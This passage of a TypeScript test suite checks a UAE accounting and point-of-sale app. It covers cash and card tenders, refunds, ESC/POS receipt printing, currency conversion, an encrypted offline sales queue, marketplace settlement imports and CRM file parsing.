	assert.equal(ask([sell('bag', '300')], { tag: 'T1' }, { tourist_refunds: false }), 'not_in_scheme');
	assert.equal(ask([sell('bag', '300')], { tag: 'T1' }, {}), null, 'a server that does not say: it checks');
	assert.deepEqual([ask([], { cash: '54999.99' }), ask([], { cash: '55000.00' }), ask([], { cash: '55000.00', named: true })], [null, 'cdd_required', null]);
	assert.equal(ask([], { cash: '55000.00' }, { cash_limit: null }), null);
});

test('card refund retries replace only definitive failures', async () => {
	const ops = {};
	const refund = (card: string, status: 'pending' | 'approved' | 'declined' | 'failed' | 'cancelled') =>
		cardRefund(ops, card, '50.00', async (operation) => ({ operation, status, transaction_id: card }));
	const paid = await refund('first', 'approved');
	const pending = await refund('second', 'pending');
	await assert.rejects(cardRefund(ops, 'second', '50.00', async () => { throw Error('reply lost'); }));
	const declined = await refund('second', 'declined');
	assert.equal(declined.operation, pending.operation);
	const failed = await refund('second', 'failed');
	assert.notEqual(failed.operation, declined.operation);
	const cancelled = await refund('second', 'cancelled');
	assert.notEqual(cancelled.operation, failed.operation);
	assert.notEqual((await refund('second', 'approved')).operation, cancelled.operation);
	assert.equal((await refund('first', 'approved')).operation, paid.operation);
	await cardRefund(ops, 'reloaded', '50.00', async () => ({ operation: 'held', status: 'pending', transaction_id: 'reloaded' }));
	assert.equal((await refund('reloaded', 'approved')).operation, 'held');
});

test('receipts name each tender as it appears in the register report', () => {
	assert.equal(tenderLabel('loyalty'), 'pos.tender.loyalty');
	assert.equal(tenderLabel('cash'), 'pos.tender.cash');
	assert.equal(tenderLabel('card'), 'pos.tender.card');
});

test('point of sale: tenders, change and banknotes', () => {
	assert.deepEqual(tenderState('110.80', '', '120'), { left: '0.00', change: '9.20', error: null });
	assert.deepEqual(tenderState('63.00', '40', '20'), { left: '3.00', change: '0.00', error: null });
	assert.equal(tenderState('63.00', '70', '').error, 'card_over');
	assert.equal(tenderState('63.00', '', '1.234').error, 'invalid');
	// Loyalty points pay part of it (B155): cash settles the rest, with change; never more points than the total.
	assert.deepEqual(tenderState('110.25', '', '110', undefined, '5.00'), { left: '0.00', change: '4.75', error: null });
	assert.deepEqual(tenderState('110.25', '', '100', undefined, '5.00'), { left: '5.25', change: '0.00', error: null });
	assert.equal(tenderState('110.25', '', '', undefined, '110.26').error, 'invalid');
	assert.equal(tenderState('100.00', '', '200', { amount: '-10', rate: '3.6725' }).error, 'invalid', 'negative foreign cash');
	assert.equal(tenderState('100.00', '', '-10', { amount: '50', rate: '3.6725' }).error, 'invalid', 'negative cash');
	assert.deepEqual(tenders('40', '30'), [{ method: 'card', amount: '40' }, { method: 'cash', amount: '30' }]);
	assert.deepEqual(tenders('', '0'), []);
	assert.deepEqual(quickCash('110.80'), ['115.00', '120.00', '150.00', '200.00']);
	assert.deepEqual(quickCash('0.00'), []);
});

import { concat, DOTS, drawerKick, feedCut, INIT, raster, rasterHeader, toBits } from './escpos.ts';

const hexOf = (b: Uint8Array) => [...b].map((x) => x.toString(16).padStart(2, '0')).join(' ');

test('ESC/POS: init, feed and cut, drawer kick on both pins, paper widths', () => {
	assert.equal(hexOf(INIT), '1b 40');
	assert.equal(hexOf(feedCut()), '1b 64 04 1d 56 01');
	assert.equal(hexOf(drawerKick(2)), '1b 70 00 19 fa'); // 25 × 2 ms on, 250 × 2 ms off
	assert.equal(hexOf(drawerKick(5)), '1b 70 01 19 fa');
	assert.deepEqual([DOTS[58], DOTS[80]], [384, 576]);
	assert.equal(hexOf(concat(INIT, Uint8Array.of(1), new Uint8Array())), '1b 40 01');
});

test('ESC/POS: GS v 0 header, rows packed MSB first, tall images in bands', () => {
	assert.equal(hexOf(rasterHeader(72, 255)), '1d 76 30 00 48 00 ff 00'); // 576 dots = 72 bytes
	assert.equal(hexOf(rasterHeader(300, 1000)), '1d 76 30 00 2c 01 e8 03');
	// A 10-dot row takes 2 bytes; dots 0, 7, 8 and 9 printed.
	const row = Uint8Array.from({ length: 10 }, (_, x) => ([0, 7, 8, 9].includes(x) ? 0 : 255));
	const bits = toBits({ width: 10, height: 1, data: row });
	assert.equal(hexOf(bits.data), '81 c0');
	assert.equal(hexOf(raster(bits)), '1d 76 30 00 02 00 01 00 81 c0');
	// 600 rows of 16 dots: blocks of 255, 255 and 90 rows, the data unchanged and in order.
	const tall = { width: 16, height: 600, data: Uint8Array.from({ length: 1200 }, (_, i) => i % 251) };
	const out = raster(tall);
	assert.equal(out.length, 3 * 8 + 1200);
	assert.equal(hexOf(out.subarray(0, 8)), '1d 76 30 00 02 00 ff 00');
	assert.equal(hexOf(out.subarray(8 + 510, 8 + 510 + 8)), '1d 76 30 00 02 00 ff 00');
	assert.equal(hexOf(out.subarray(2 * (8 + 510), 2 * (8 + 510) + 8)), '1d 76 30 00 02 00 5a 00');
	assert.deepEqual([...out.subarray(8, 8 + 510), ...out.subarray(526, 1036), ...out.subarray(1044)], [...tall.data]);
});

test('ESC/POS: threshold and Floyd–Steinberg on tiny images', () => {
	// RGBA: black, grey 127, grey 128, transparent black (paper) → printed, printed, blank, blank.
	const rgba = Uint8Array.of(0, 0, 0, 255, 127, 127, 127, 255, 128, 128, 128, 255, 0, 0, 0, 0);
	assert.equal(hexOf(toBits({ width: 4, height: 1, data: rgba }).data), 'c0');
	// Mid grey: blank by threshold, about half the dots by dithering; black and white stay exact.
	const grey = (v: number) => ({ width: 8, height: 8, data: new Uint8Array(64).fill(v) });
	const dots = (b: Uint8Array) => [...b].reduce((n, x) => n + x.toString(2).replaceAll('0', '').length, 0);
	assert.equal(dots(toBits(grey(128)).data), 0);
	const half = dots(toBits(grey(128), true).data);
	assert.ok(half >= 28 && half <= 36, `dithered dots: ${half}`);
	assert.equal(dots(toBits(grey(0), true).data), 64);
	assert.equal(dots(toBits(grey(255), true).data), 0);
	assert.ok(dots(toBits(grey(64), true).data) > dots(toBits(grey(192), true).data), 'darker grey, more dots');
});

test('point of sale: other currencies at the Central Bank rate, foreign cash, offline receipts', () => {
	assert.equal(divRound4('40', '3.6725'), '10.8918'); // 10.891763… as the server rounds it
	assert.equal(divRound4('1', '3'), '0.3333');
	assert.equal(valueIn('50', '3.6725'), '183.63'); // 183.625 → 183.63
	assert.equal(priceIn({ price: '40', currency: 'AED' }, { code: 'USD', rate: '3.6725' }), '10.8918');
	assert.equal(priceIn({ price: '12', currency: 'USD' }, { code: 'USD', rate: '3.6725' }), '12');
	assert.equal(priceIn({ price: '12', currency: 'EUR' }, { code: 'AED' }), '');
	const item = { id: 'd', name: 'Dates', item_type: 'G' as const, unit_code: 'H87', price: '40', currency: 'AED', tax_category: 'S' as const, on_hand: null };
	const usd = cartTotals([{ item, quantity: '1', discount: '' }], '', { code: 'USD', rate: '3.6725' });
	assert.deepEqual([usd.tax_inclusive, usd.tax_total_aed], ['11.43', '1.98']); // VAT in AED for the tax invoice
	assert.deepEqual(tenderState('110.80', '', '', { amount: '50', rate: '3.6725' }), { left: '0.00', change: '72.83', error: null });
	assert.deepEqual(tenders('', '', { currency: 'USD', amount: '50' }), [{ method: 'cash', amount: '50', currency: 'USD' }]);
	assert.equal(receiptNumber('POS-12-', 7), 'POS-12-0007');
	const r = offlineReceipt({
		number: 'POS-12-0007', soldAt: '2026-12-11T20:30:00Z', seller: { legal_name: 'Falcon' } as never,
		lines: [{ description: 'Dates', item_type: 'G', quantity: '2', unit_code: 'H87', unit_price: '40', tax_category: 'S' }],
		sale: { code: 'AED' }, given: [{ method: 'cash', amount: '50', currency: 'USD' }], rates: [{ code: 'USD', rate: '3.6725', date: '2026-12-11' }]
	});
	assert.equal(r.document.totals.tax_inclusive, '84.00');
	assert.equal(r.document.issue_date, '2026-12-12', 'the sale day in the UAE');
	assert.deepEqual([r.tenders, r.change, r.foreign[0]!.value], [[{ method: 'cash', amount: '84.00' }], '99.63', '183.63']);
});

test('offline queue: sealed at rest, sent in order, stops on the network or a refusal', async () => {
	const store = { ...memoryStore(), durable: true };
	const key = await sessionKey(store, 's1');
	const sealed = await seal(key, 'a', { x: 1 });
	assert.deepEqual(await unseal(key, 'a', sealed), { x: 1 });
	await assert.rejects(unseal(key, 'b', sealed), 'bound to its label');
	const bytes = new Uint8Array(sealed.data.slice(0));
	bytes[0] = bytes[0]! ^ 1;
	await assert.rejects(unseal(key, 'a', { iv: sealed.iv, data: bytes.buffer }), 'tampering is detected');
	assert.equal(await sessionKey(store, 's1'), key, 'one key per session');
	const till = await Till.open(store, 's1');
	await till.cache('items', [{ id: 'd' }]);
	assert.deepEqual(await till.cache('items'), [{ id: 'd' }]);
	assert.equal(JSON.stringify([...(await store.keys('cache'))]).includes('"d"'), false);
	const sale = (seq: number) => Promise.resolve({ entry: { seq, body: { n: seq }, receipt: {} }, number: `POS-1-00${seq}` });
	for (let i = 0; i < 3; i++) await till.enqueue(9, sale);
	assert.deepEqual((await till.pending()).map((q) => q.seq), [9, 10, 11]);
	const sent: number[] = [];
	const net = new Error('network');
	const numberOf = (q: Queued) => `POS-1-00${q.seq}`;
	let r = await till.sync<{ n: number }, unknown>(
		async (b) => {
			if (b.n === 10) throw net;
			sent.push(b.n);
			return { number: `POS-1-000${b.n}`, conflicts: b.n === 9 ? ['price'] : [] };
		},
		numberOf, (e) => e === net, () => 'refused'
	);
	assert.deepEqual([r, sent], [{ sent: 1, failed: null }, [9]]);
	r = await till.sync<{ n: number }, unknown>(async () => { throw new Error('closed'); }, numberOf, (e) => e === net, () => 'refused');
	const failed = (await till.pending())[0]!;
	assert.deepEqual(r, { sent: 0, failed: { seq: 10, ticket: failed.ticket } });
	assert.deepEqual((await till.pending()).map((q) => q.seq), [10, 11], 'a refusal keeps the rest for the manager');
	await till.drop(failed, 'POS-1-0010', 'dropped');
	const log = await till.history();
	assert.ok(log.some((l) => l.status === 'synced' && l.message === 'price'));
	assert.ok(log.some((l) => l.status === 'failed' && l.message === 'refused'));
	await till.shred();
	assert.deepEqual([await store.keys('queue'), await store.get('meta', 'key:s1')], [[], undefined]);
});

test('online reservations precede offline printing and only the latest refusal can release its number', async () => {
	const store = { ...memoryStore(), durable: true };
	const a = await Till.open(store, 'online');
	const b = await Till.open(store, 'online');
	const sale = async (seq: number) => ({ entry: { seq, body: { seq }, receipt: {} }, number: `N${seq}` });
	const pending = await a.enqueue(7, sale, true);
	const next = await b.enqueue(7, sale);
	assert.equal(next.seq, 8, '7 still awaits the server reply');
	assert.equal((await b.sync(async () => ({ number: 'N7' }), () => '', () => false, String)).sent, 0);
	assert.equal(await a.settle(pending, 'refused'), false, '8 already printed, so 7 needs a void');
	assert.equal((await b.pending())[0]?.refused, true);
	await b.drop(pending, 'N7', 'voided');
	await b.drop(next, 'N8', 'sent');
	const last = await a.enqueue(7, sale, true);
	assert.equal(last.seq, 9);
	assert.equal(await a.settle(last, 'refused'), true);
	const now = await b.enqueue(7, sale);
	assert.equal(now.seq, 9);
	assert.equal(await a.settle(last, 'refused'), false, 'a stale refusal cannot cancel the replacement');
	await a.drop(last, 'N9', 'earlier attempt');
	assert.equal((await a.pending())[0]?.ticket, now.ticket, 'dropping the earlier failure must keep the new sale');
});

test('offline numbers: taken with their sale in one write, by one tab, never replaced, reused or lost', async () => {
	const store = { ...memoryStore(), durable: true };
	const [tabA, tabB] = [await Till.open(store, 's2'), await Till.open(store, 's2')];
	const sale = (tab: string) => (seq: number) =>
		new Promise<{ entry: Queued; number: string }>((ok) => setTimeout(() => ok({ entry: { seq, body: { tab }, receipt: {} }, number: `N${seq}` }), 1));
	// Both tabs start from the server's next number 4 at once: every sale gets its own number, none is lost.
	const got = await Promise.all([tabA.enqueue(4, sale('a')), tabB.enqueue(4, sale('b')), tabA.enqueue(4, sale('a')), tabB.enqueue(4, sale('b'))]);
	assert.deepEqual(got.map((e) => e.seq).sort(), [4, 5, 6, 7]);
	assert.deepEqual((await tabB.pending()).map((q) => q.seq), [4, 5, 6, 7], 'four sales queued, none replaced');
	assert.equal((await tabA.enqueue(10, sale('a'))).seq, 10, 'never behind the server');
	// A write that aborts (a full disk) takes no number: the next sale gets it, nothing is skipped.
	store.abortNext();
	await assert.rejects(tabA.enqueue(4, sale('a')));
	const last = await tabA.enqueue(4, sale('a'));
	assert.equal(last.seq, 11);
	await tabA.drop(last, 'N11', 'dropped');
	assert.equal((await tabB.enqueue(4, sale('b'))).seq, 12, 'a dropped number is not taken again');
	// Closing: refused while sales wait, in any tab; while one tab closes, no tab queues.
	assert.equal(await tabA.beginClose(), false);
	for (const q of await tabA.pending()) await tabA.drop(q, `N${q.seq}`, 'sent');
	assert.equal(await tabA.beginClose(), true);
	await assert.rejects(tabB.enqueue(4, sale('b')), /closing/);
	await tabA.endClose();
	assert.equal((await tabB.enqueue(4, sale('b'))).seq, 13);
	await tabA.shred();
	assert.equal((await tabA.enqueue(1, sale('a'))).seq, 1, 'a new session counts from the server again');
});

test('offline: a register closed in one tab takes no sale from a stale tab, then or later', async () => {
	const store = { ...memoryStore(), durable: true };
	const [tabA, tabB] = [await Till.open(store, 's4'), await Till.open(store, 's4')];
	const sale = (seq: number) => Promise.resolve({ entry: { seq, body: {}, receipt: {} }, number: `N${seq}` });
	assert.equal(await tabA.beginClose(), true);
	await tabA.markClosed();
	await tabA.shred();
	assert.equal(await tabB.beginClose(), false, 'a stale close cannot replace the permanent mark');
	await tabB.endClose();
	await assert.rejects(tabB.enqueue(1, sale), /closing/, 'the stale tab still holds its key');
	await assert.rejects((await Till.open(store, 's4')).enqueue(1, sale), /closing/, 'nor a tab opened afterwards');
	assert.equal(await store.get('meta', 'closing:s4'), 'closed', 'kept for good, not a lapsing time');
	assert.deepEqual(await tabB.pending(), []);
});

test('offline sales stay blocked when a close may already have succeeded', async () => {
	const store = { ...memoryStore(), durable: true };
	const [tabA, tabB] = [await Till.open(store, 'lost'), await Till.open(store, 'lost')];
	const sale = (seq: number) => Promise.resolve({ entry: { seq, body: {}, receipt: {} }, number: `N${seq}` });
	assert.equal(await tabA.beginClose(), true);
	await tabA.endClose(false); // reply lost
	await assert.rejects(tabB.enqueue(1, sale), /closing/);
	assert.equal(await tabB.beginClose(), true, 'the cashier can retry the close immediately');
	await tabB.markClosed();
	await tabA.endClose();
	await assert.rejects(tabB.enqueue(1, sale), /closing/);
});

test('a timed-out close permits only another close until the register state is known', async () => {
	const store = { ...memoryStore(), durable: true };
	const tab = await Till.open(store, 'slow');
	const sale = (seq: number) => Promise.resolve({ entry: { seq, body: {}, receipt: {} }, number: `N${seq}` });
	await store.put('meta', 'closing:slow', Date.now() - 150_000);
	await assert.rejects(tab.enqueue(1, sale), /closing/);
	assert.equal(await tab.beginClose(), true);
	await tab.markClosed();
	await assert.rejects(tab.enqueue(1, sale), /closing/);
});

test('offline receipts require a durable store', async () => {
	const store = memoryStore();
	const till = await Till.open(store, 'volatile');
	await assert.rejects(till.enqueue(1, async (seq) => ({ entry: { seq, body: {}, receipt: {} }, number: '1' })), /storage/i);
	assert.deepEqual(await till.pending(), []);
});

test('offline keys: two tabs opening a session at once share one key and one device id', async () => {
	const store = { ...memoryStore(), durable: true };
	const keys = await Promise.all([sessionKey(store, 's3'), sessionKey(store, 's3')]);
	assert.equal(keys[0], keys[1]);
	const tabs = await Promise.all([Till.open(store, 's3'), Till.open(store, 's3')]);
	await tabs[0].enqueue(1, (seq) => Promise.resolve({ entry: { seq, body: 'x', receipt: {} }, number: 'N1' }));
	assert.equal((await tabs[1].pending()).length, 1, 'what one tab sealed the other opens');
	const ids = await Promise.all([deviceId(store), deviceId(store)]);
	assert.equal(ids[0], ids[1]);
	// A write that aborts is not acknowledged.
	store.abortNext();
	await assert.rejects(store.put('meta', 'x', 1));
	assert.equal(await store.get('meta', 'x'), undefined);
});

test('terminal: only the unpaid balance is charged, amounts compared as money', () => {
	const approved = [{ method: 'card' as const, amount: '100', terminal: { operation: 'a' } }];
	assert.equal(cardDue('105.00', approved), '5.00', 'a partial approval: the rest only');
	assert.equal(cardDue('100.00', approved), '0.00');
	assert.equal(cardDue('90', approved), '0.00', 'never below what was approved');
	assert.equal(cardDue('105', []), '105.00');
	assert.ok(sameAmount('10', '10.00'));
	assert.ok(!sameAmount('10', '10.01'));
	assert.ok(!sameAmount('', 'x'));
});

// The same synthetic reports the server's integration test books (backend/tests/marketplaces.rs): what the
// browser sends for each must be exactly the committed JSON.
const fixture = (name: string) => readFileSync(new URL(`../../../backend/tests/fixtures/marketplaces/${name}`, import.meta.url), 'utf8');

test('malformed marketplace payout amounts are flagged on the source row', () => {
	const csv = parseCsv('Payout,Date\n1.2e+,2026-03-01\n');
	const map = settlementMapping(csv.headers, 'amazon_v2');
	map.payout = 0;
	map.payout_date = 1;
	const settled = mapSettlement(csv, map, 'amazon_v2');
	assert.deepEqual(settled.problems, [{ line: 2, error: 'amount' }]);
	assert.deepEqual(settled.payouts, []);
});

test('marketplace presets map the synthetic noon and Amazon reports', () => {
	for (const [file, preset] of [['noon-statement-detail.csv', 'noon_statement'], ['amazon-v2-settlement.tsv', 'amazon_v2']] as const) {
		const csv = parseCsv(fixture(file));
		const out = mapSettlement(csv, settlementMapping(csv.headers, preset), preset);
		assert.deepEqual(out.problems, [], file);
		const { reference, payouts, rows } = out;
		assert.deepEqual(JSON.parse(JSON.stringify({ reference, payouts, rows })), JSON.parse(fixture(file.replace(/\.\w+$/, '.json'))), file);
	}
});

test('marketplace import starts each report without previous evidence or overlap approval', async () => {
	const { settlementForm } = await import('./marketplaces.ts');
	const first = settlementForm();
	first.feeInvoice = 'F1';
	first.feeExpense = 'first';
	first.overlapOk = true;
	const next = settlementForm();
	assert.deepEqual([next.feeInvoice, next.feeExpense, next.overlapOk], ['', '', false]);
});

test('partial marketplace credits can keep the exact VAT allocation when editing a memo', () => {
	const pct = '49.999500005';
	assert.equal(recoveryPercent(pct, 'marketplace', true), true);
	assert.equal(percentOf('1000.01', pct), '500.00');
	assert.equal(recoveryPercent(pct, 'marketplace', false), false);
	assert.equal(recoveryPercent(pct, 'card', true), false);
	assert.equal(recoveryPercent('100.000000000001', 'marketplace', true), false);
});

test('Amazon detail and payout inherit the settlement header currency', () => {
	for (const currency of ['USD', 'AED']) {
		const csv = parseCsv('settlement-id,deposit-date,total-amount,currency,transaction-type,amount-type,amount,posted-date\n' +
			`S100,2026-03-15,100,${currency},,,,\n` +
			'S100,,,,Order,ItemPrice,100,2026-03-14\n');
		const out = mapSettlement(csv, settlementMapping(csv.headers, 'amazon_v2'), 'amazon_v2');
		if (currency === 'USD') {
			assert.ok(out.problems.some((p) => p.line === 2 && p.error === 'currency'));
			assert.deepEqual([out.rows, out.payouts], [[], []]);
		} else {
			assert.equal(out.problems.length, 0);
			assert.equal(out.rows[0]!.amount, '100.00');
			assert.equal(out.payouts[0]!.amount, '100.00');
		}
	}
});

test('noon transaction totals without a payment row are not payouts', () => {
	const csv = parseCsv('Transaction Date,Order Number,Transaction Type,Currency,Net Proceeds,Referral Fee,Total\n' +
		'2026-03-01,N1,Order,AED,100,-5,95\n2026-03-01,N2,Order,AED,200,-10,190\n');
	const out = mapSettlement(csv, settlementMapping(csv.headers, 'noon_transactions'), 'noon_transactions');
	assert.equal(out.rows.length, 4);
	assert.deepEqual(out.payouts, []);
});

test('marketplace summaries keep destinations separate before netting', () => {
	const csv = parseCsv(
		'Transaction Date,Order Number,Transaction Type,Emirate,Net Proceeds\n' +
			'2027-03-01,,Order,Sharjah,105.00\n' +
			'2027-03-01,,Order,AE-DU,210.00\n'
	);
	const out = mapSettlement(csv, settlementMapping(csv.headers, 'noon_transactions'), 'noon_transactions');
	assert.deepEqual(out.rows.map((r) => [r.emirate, r.amount]), [['SHJ', '105.00'], ['DXB', '210.00']]);
});

test('a refund without an order number is not netted with the sales of its day', () => {
	const csv = parseCsv(
		'Transaction Date,Order Number,Transaction Type,Net Proceeds,Shipping Credits\n' +
			'2026-04-04,,Order,10500.00,-5.00\n' + // a promotion lowers its own sale
			'2026-04-04,,Refund,-2100.00,10.00\n' +
			'2026-04-10,,Refund,-1050.00,\n' +
			'2026-04-10,A1,Order,210.00,\n' +
			'2026-04-10,A1,Refund,-105.00,\n'
	);
	const out = mapSettlement(csv, settlementMapping(csv.headers, 'noon_transactions'), 'noon_transactions');
	assert.deepEqual(out.rows.map((r) => [r.date, r.order, r.amount]), [
		['2026-04-04', undefined, '10495.00'],
		['2026-04-04', undefined, '-2090.00'],
		['2026-04-10', undefined, '-1050.00'],
		['2026-04-10', 'A1', '105.00']
	]);
});

test('settlement mapping: types, fee signs, payout rows, currencies and dates', () => {
	assert.equal(parseCsv('a\tb\n1\t2\n').headers[1], 'b', 'tab-separated');
	assert.equal(presetKind('Order / ItemPrice / Tax', 'amazon_v2'), 'sale');
	assert.equal(presetKind('ServiceFee / other-transaction / Subscription Fee Tax', 'amazon_v2'), 'fee_vat');
	assert.equal(presetKind('other-transaction / Previous Reserve Amount Balance', 'amazon_v2'), 'other');
	assert.equal(presetKind('Payment', 'noon_transactions'), 'payout');
	const csv = parseCsv(
		'Transaction Date,Order Number,Transaction Type,Currency,Net Proceeds,Referral Fee,Total\n' +
			'2027-03-01,N1,Order,AED,105.00,10.00,95.00\n' +
			'2027-03-02,,Payment,AED,,,-95.00\n' +
			'2027-03-03,N2,Order,SAR,50.00,5.00,45.00\n' +
			',N3,Order,AED,10.00,,10.00\n' +
			'2027-03-04,N4,Subtotal,AED,1.00,,1.00\n'
	);
	const m = settlementMapping(csv.headers, 'noon_transactions');
	m.fees_positive = true;
	m.kinds = { Subtotal: 'ignore' };
	const out = mapSettlement(csv, m, 'noon_transactions');
	assert.deepEqual(out.rows, [
		{ date: '2027-03-01', order: 'N1', kind: 'sale', amount: '105.00' },
		{ date: '2027-03-01', order: 'N1', kind: 'fee', amount: '-10.00' }
	]);
	assert.deepEqual(out.payouts, [{ date: '2027-03-02', amount: '95.00', reference: undefined }]);
	assert.deepEqual(out.problems, [{ line: 4, error: 'currency' }, { line: 5, error: 'date' }]);
	assert.deepEqual(out.types.map((t) => t.key), ['Order', 'Payment', 'Subtotal']);
});

import { answer as portalAnswer, PortalError, type PortalQuote } from './portal.ts';

test('portal answers carry the quote version; a changed quote asks for a reload', async () => {
	const realFetch = globalThis.fetch;
	const sent: RequestInit[] = [];
	const reply = (status: number, error: string) => async (_: unknown, init?: RequestInit) => {
		sent.push(init ?? {});
		return new Response(JSON.stringify({ error }), { status });
	};
	const l = { id: 'p1', key: new Uint8Array(32), proof: 'x' };
	const q = { id: 'q1', version: '2026-12-11T10:00:00.123456Z' } as PortalQuote;
	try {
		globalThis.fetch = reply(409, 'quote_changed') as typeof fetch;
		await assert.rejects(portalAnswer(l, q, 'accepted'), (e) => e instanceof PortalError && e.code === 'changed');
		assert.deepEqual(JSON.parse(String(sent[0].body)), { decision: 'accepted', version: q.version });
		globalThis.fetch = reply(409, 'quote_closed') as typeof fetch;
		await assert.rejects(portalAnswer(l, q, 'declined'), (e) => e instanceof PortalError && e.code === 'closed');
	} finally {
		globalThis.fetch = realFetch;
	}
});

import { isStep, nextStep, SETUP_STEPS, showReminder, unfinished, untouched, type SetupStatus } from './setup.ts';

test('first setup: next untouched step wraps around, skipped steps stay unfinished, the reminder hides', () => {
	const status = (marks: Partial<SetupStatus['steps']>, dismissed = false): SetupStatus => ({
		steps: { ...Object.fromEntries(SETUP_STEPS.map((id) => [id, 'todo'])), ...marks } as SetupStatus['steps'],
		dismissed
	});
	const s = status({ email: 'done', einvoicing: 'skipped', corrections: 'done', ai: 'done' });
	assert.equal(nextStep(s, 'email'), 'payments', 'skipped and done steps are not reopened');
	assert.equal(nextStep(status({ team: 'skipped', email: 'done' }), 'team'), 'einvoicing', 'wraps to the start');
	assert.equal(nextStep(status(Object.fromEntries(SETUP_STEPS.map((id) => [id, 'skipped']))), 'bank'), null);
	assert.deepEqual(unfinished(s).slice(0, 2), ['einvoicing', 'payments']);
	assert.equal(untouched(s).length, SETUP_STEPS.length - 4);
	assert.ok(showReminder(s) && !showReminder(status({}, true)) && !showReminder(null));
	assert.ok(!showReminder(status(Object.fromEntries(SETUP_STEPS.map((id) => [id, 'done'])))), 'nothing left');
	assert.ok(isStep('crm') && !isStep('fax') && !isStep(null));
	// The backend keeps the same list (backend/src/setup.rs STEPS).
	const rust = readFileSync(new URL('../../../backend/src/setup.rs', import.meta.url), 'utf8');
	assert.deepEqual([...rust.match(/pub const STEPS[^=]*=\s*&\[([^\]]*)\]/)![1]!.matchAll(/"(\w+)"/g)].map((m) => m[1]), [...SETUP_STEPS]);
});

import { API_SOURCES, CRM_SOURCES, FIELDS, FILE_KINDS, PRESETS, crmFile, currencyCode, detectKind, readFile, readHtmlTable, toBundle, truthy, type CrmFile, type CrmSource } from './crmimport.ts';

const crmFixtures = new URL('../../../backend/tests/fixtures/crm/', import.meta.url);

async function crmFiles(source: CrmSource, names: string[]): Promise<CrmFile[]> {
	const out: CrmFile[] = [];
	for (const n of names) {
		const b = readFileSync(new URL(n, crmFixtures));
		for (const t of await readFile(n, b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer, source)) out.push(crmFile(source, t.name, t.csv));
	}
	return out;
}

// The bundles are the backend's fixtures too (backend/tests/crm_import.rs imports them).
test('CRM amounts use exact spreadsheet values and mark malformed grouping', () => {
	const deals = crmFile('hubspot', 'deals.csv', parseCsv('Deal Name,Amount\nX,1.2E+4\nY,"1,2,34"\n'));
	assert.deepEqual(toBundle([deals], 'YMD').deals.map((d) => d.amount), ['12000.00', '#VALUE!']);
});

test('CRM presets turn the synthetic exports of every app into the expected bundle', async () => {
	const folder = (s: string) => readdirSync(new URL(`${s}/`, crmFixtures)).sort().map((n) => `${s}/${n}`);
	const cases: [CrmSource, string[]][] = [
		['salesforce', ['salesforce-export.zip']],
		['salesforce', folder('salesforce')],
		...CRM_SOURCES.filter((s) => s !== 'salesforce' && s !== 'other').map((s): [CrmSource, string[]] => [s, folder(s)])
	];
	for (const [source, names] of cases) {
		const files = await crmFiles(source, names);
		assert.deepEqual(files.filter((f) => f.kind === 'skip').map((f) => f.name), [], `${source}: every file recognised`);
		const expected = JSON.parse(readFileSync(new URL(`${source}.json`, crmFixtures), 'utf8'));
		assert.deepEqual(JSON.parse(JSON.stringify(toBundle(files, PRESETS[source].date))), expected, source);
	}
	// The ZIP brings only the objects the preset knows (not AccountHistory.csv), and Latin-1 reads as Latin-1.
	const zip = await crmFiles('salesforce', ['salesforce-export.zip']);
	assert.equal(zip.length, 8);
	assert.ok(toBundle(zip, 'YMD').accounts.some((a) => a.name === 'Café Nour LLC'));
});

test('a document date more than a year away is asked about, a likely one is not', () => {
	const today = '2026-12-27';
	for (const wrong of ['2062-12-27', '2016-12-27', '1926-12-27', '0206-12-27', '2025-12-26', '2027-12-28']) assert.ok(unlikelyDate(wrong, today), wrong);
	for (const fine of ['2026-11-30', '2026-12-27', '2025-12-27', '2027-12-27', '', '2026-13']) assert.ok(!unlikelyDate(fine, today), fine);
});

test('a pasted loan schedule: amounts keep their thousands, and a line that cannot be told apart is refused', () => {
	assert.deepEqual(parseSchedule('2026-01-31;1,500.50;20\n2026-02-28\t1500,50\t20,5\n\n2026-03-31, 1500.50, 20\n2026-04-30,1500'), [
		{ date: '2026-01-31', principal: '1500.50', interest: '20' },
		{ date: '2026-02-28', principal: '1500.50', interest: '20.5' },
		{ date: '2026-03-31', principal: '1500.50', interest: '20' },
		{ date: '2026-04-30', principal: '1500', interest: '0' }
	]);
	assert.equal(parseSchedule('2026-01-31,1,500.50,20')[0]!.principal, '1,500.50,20', 'no number');
	i18n.locale = 'es';
	try {
		assert.equal(isDecimal(parseSchedule('2026-01-31;15.000;20')[0]!.principal, 2), false, 'fifteen thousand or fifteen');
	} finally {
		i18n.locale = 'en';
	}
});

test('text files: one reader for UTF-8, UTF-16 and the Windows encodings of Arabic and Western Excel', async () => {
	const line = 'تحويل من النور,1050.00';
	// The same line as Arabic Excel saves it.
	const arabic = Uint8Array.from([0xca, 0xcd, 0xe6, 0xed, 0xe1, 0x20, 0xe3, 0xe4, 0x20, 0xc7, 0xe1, 0xe4, 0xe6, 0xd1, ...Buffer.from(',1050.00')]);
	assert.equal(decode(arabic), line);
	assert.equal(await readText(new Blob([line])), line);
	const le = Buffer.from('\ufeff' + line, 'utf16le');
	assert.equal(decode(new Uint8Array(le)), line);
	assert.equal(decode(new Uint8Array(le.swap16())), line);
	assert.equal(decode(new Uint8Array(Buffer.from('\ufeffa,b'))), 'a,b', 'the UTF-8 mark is no text');
	for (const western of ['Müller Straße GmbH,Ñandú', 'CAFÉ GARÇON', 'año,15', 'Smørrebrød Ø']) assert.equal(decode(new Uint8Array(Buffer.from(western, 'latin1'))), western);
	assert.equal(decode(Uint8Array.from([...arabic, ...Buffer.from('\nABC LLC\n')])), `${line}\nABC LLC\n`);
	assert.equal(decode(new Uint8Array()), '');
});

test('CRM files: kinds by columns, encodings, HTML tables, currencies and yes/no', () => {
	assert.equal(detectKind('other', 'export.csv', ['Deal Name', 'Stage', 'Amount', 'Close Date']).kind, 'deals');
	assert.equal(detectKind('other', 'export.csv', ['First Name', 'Last Name', 'Email', 'Company']).kind, 'contacts');
	assert.equal(detectKind('other', 'export.csv', ['Subject', 'Due Date', 'Status']).kind, 'tasks');
	assert.equal(detectKind('other', 'export.csv', ['Colour', 'Size']).kind, 'skip');
	assert.equal(detectKind('salesforce', 'OpportunityStage.csv', []).kind, 'stages', 'the stage file is not taken for deals');
	assert.deepEqual(detectKind('zoho', 'Calls_001.csv', []), { kind: 'tasks', activity: 'call' });
	assert.equal(decode(new Uint8Array([0x43, 0x61, 0x66, 0xe9]), 'windows-1252'), 'Café');
	assert.equal(decode(new Uint8Array([0xc8, 0xec, 0xff]), 'windows-1251'), 'Имя');
